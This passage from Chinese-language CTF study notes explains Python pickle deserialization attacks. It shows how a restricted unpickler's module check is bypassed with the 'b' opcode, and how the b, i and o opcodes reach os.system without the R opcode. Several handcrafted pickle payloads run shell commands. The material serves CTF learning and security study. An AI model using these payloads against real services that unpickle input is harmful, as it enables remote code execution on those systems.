# \x80\x04\x950\x00\x00\x00\x00\x00\x00\x00\x8c\x08__main__\x94\x8c\x01B\x94\x93\x94)\x81\x94}\x94(\x8c\x03num\x94ctest4\nnum\n\x8c\x06passwd\x94ctest4\npasswd\nub.
# 这样就可以，然后进行base64编码。在反序列化后，test4.num 和test4.passwd 就是test4.py的num 和 passwd的值。比较肯定相等。
```

![image\.png](图片和附件/image%205.png)

### 绕过c指令module限制

```Python
import pickle, base64, io
import test4   #请注意这里的test4.py中内容为num = 0，passwd = "password"（其实随便取，题目就是要绕过passwd判断）

class B:
    def __init__(self, num, passwd):
        self.num = num
        self.passwd = passwd

    def __eq__(self,other):
        return type(other) is B and self.passwd == other.passwd and self.num == other.num
class restrictUnpickler(pickle.Unpickler):
    def find_class(self,module,name):
        if module == "__main__": #这里c指令只能先读取module，上一个模块的payload不管用了。
            return globals()[name]
        raise pickle.UnpicklingError("global %s.%s is Forbidden"%(module,name))

def check(data):
    print(type(data))
    if b'R' in data:
        return 'NO REDUCE!!!'
    x = restrictUnpickler(io.BytesIO(data)).load()
    if x != B(test4.num, test4.passwd):
        return 'False!!!'
    print('Now test4.num == {} AND test4.passwd == {}.'.format(test4.num, test4.passwd))
    return 'Success!'

print(check(base64.b64decode(input())))
```

通过b指令动态修改对象属性。

```Python
abc = B('13','123456') #我们在初始化的时候，num = '13' ,passwd = '123456'
#\x80\x03c__main__\ntest4\n}(Vnum\nV13\nVpasswd\nV123456\nub0c__main__\nB\nq\x00)\x81q\x01}q\x02(X\x03\x00\x00\x00numq\x03X\x02\x00\x00\x0013q\x04X\x06\x00\x00\x00passwdq\x05X\x06\x00\x00\x00123456q\x06ub.
# 修改对象属性 \x80\x03c__main__\ntest4\n}(Vnum\nV13\nVpasswd\nV123456\nub0 这是手写的需要了解相关的指令。
# 传入序列化的值，不要传入版本号。 c__main__\nB\nq\x00)\x81q\x01}q\x02(X\x03\x00\x00\x00numq\x03X\x02\x00\x00\x0013q\x04X\x06\x00\x00\x00passwdq\x05X\x06\x00\x00\x00123456q\x06ub. base64编码
```

![image\.png](图片和附件/image%2016.png)

### 不用R指令，也可以进行rce

#### b指令

```Python
def load_build(self):
    stack = self.stack
    state = stack.pop() #ls /
    inst = stack[-1]
    setstate = getattr(inst, "__setstate__", None) #setstate = os.system
    if setstate is not None:
        setstate(state) #os.system('ls /')
        return
    slotstate = None
    if isinstance(state, tuple) and len(state) == 2:
        state, slotstate = state
    if state:  #通过这里修改反序列化对象的属性 ，比如修改为 __setstate__方法为os.system
        inst_dict = inst.__dict__
        intern = sys.intern
        for k, v in state.items():
            if type(k) is str:
                inst_dict[intern(k)] = v
            else:
                inst_dict[k] = v
    if slotstate:
        for k, v in slotstate.items():
            setattr(inst, k, v)
```

```Python
# \x80\x03c__main__\npickle\n   __main__.pickle 对象的pickle是该脚本globals()有的，没用B的原因是因为受保护。
# }(V__setstate__\ncos\nsystem\nubVdir\nb0.

# stack = [__main__.pickle,{}]
# 
# metastack = [[__main__.pickle,{}]]
# stack = ['__setstate__',os.system]
# 
# metastack = []
# stack = [__main__.pickle,{'__setstate__':os.system}]
# 
# inst = [__main__.pickle]
# state = {'__setstate__':os.system}
# 
# stack = [修改属性后的pickle对象,'dir']
# 
# os.system('dir')
# stack = [修改属性后的pickle对象]
#
# stack = []
# \x80\x03c__main__\npickle\n}(V__setstate__\ncos\nsystem\nubVdir\nb0.
# 可以执行但是会报错，建议保留B实例对象序列化的部分，尽量加到后面。
import pickle

class B:
    pass
print(pickle.dumps(B(),protocol=3))
print(globals())
pickle.loads(b'\x80\x03c__main__\npickle\n}(V__setstate__\ncos\nsystem\nubVdir\nb0c__main__\nB\nq\x00)\x81q\x01.')
```

![image\.png](图片和附件/image%204.png)

**注意：即使没有导入os模块 ，c指令也可以导入os\.system。**

#### i指令

```Python
def load_inst(self):
    module = self.readline()[:-1].decode("ascii") # os
    name = self.readline()[:-1].decode("ascii") # system
    klass = self.find_class(module, name) # os.system
    self._instantiate(klass, self.pop_mark()) #return item = dir
    
def _instantiate(self, klass, args):
    if (args or not isinstance(klass, type) or
        hasattr(klass, "__getinitargs__")):
        try:
            value = klass(*args)  #执行了函数 os.system('dir')
        except TypeError as err:
            raise TypeError("in constructor for %s: %s" %
                            (klass.__name__, str(err)), sys.exc_info()[2])
    else:
        value = klass.__new__(klass)
    self.append(value)
```

```Python
import pickle

class B:
    pass
pickle.loads(b'(Vdir\nios\nsystem\n.')
```

![image\.png](图片和附件/image%201.png)

#### 指令o

```Python
def load_obj(self):
    # Stack is ... markobject classobject arg1 arg2 ...
    args = self.pop_mark() # [os.system,'dir']
    cls = args.pop(0) # os.system args=['dir']
    self._instantiate(cls, args) #os.system('dir')
```

```Python
import pickle

class B:
    pass
pickle.loads(b'(cos\nsystem\nVdir\no.')
```

![image\.png](图片和附件/image%208.png)





## 题目

https://21346asz\.github\.io/CTFwp/GHCTF\-2025/\#GHCTF\-2025\-ezzzz\-pickle

这个里面考察的关于pickle反序列化的知识还是太少了。

https://21346asz\.github\.io/pickle/pickle/\#HFCTF\-2021\-Final\-easyflask

https://21346asz\.github\.io/pickle/pickle/\#MTCTF\-2022\-easypickle



参考内容：

https://goodapple\.top/archives/1069

https://ucasers\.cn/python%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9E%E4%B8%8E%E6%B2%99%E7%AE%B1%E9%80%83%E9%80%B8/

https://docs\.python\.org/zh\-cn/3/library/pickle\.html\#

https://blog\.foreverwl\.top/archives/1698155142455

https://zhuanlan\.zhihu\.com/p/89132768

https://www\.anquanke\.com/post/id/188981\#h3\-15

https://www\.leavesongs\.com/PENETRATION/code\-breaking\-2018\-python\-sandbox\.html

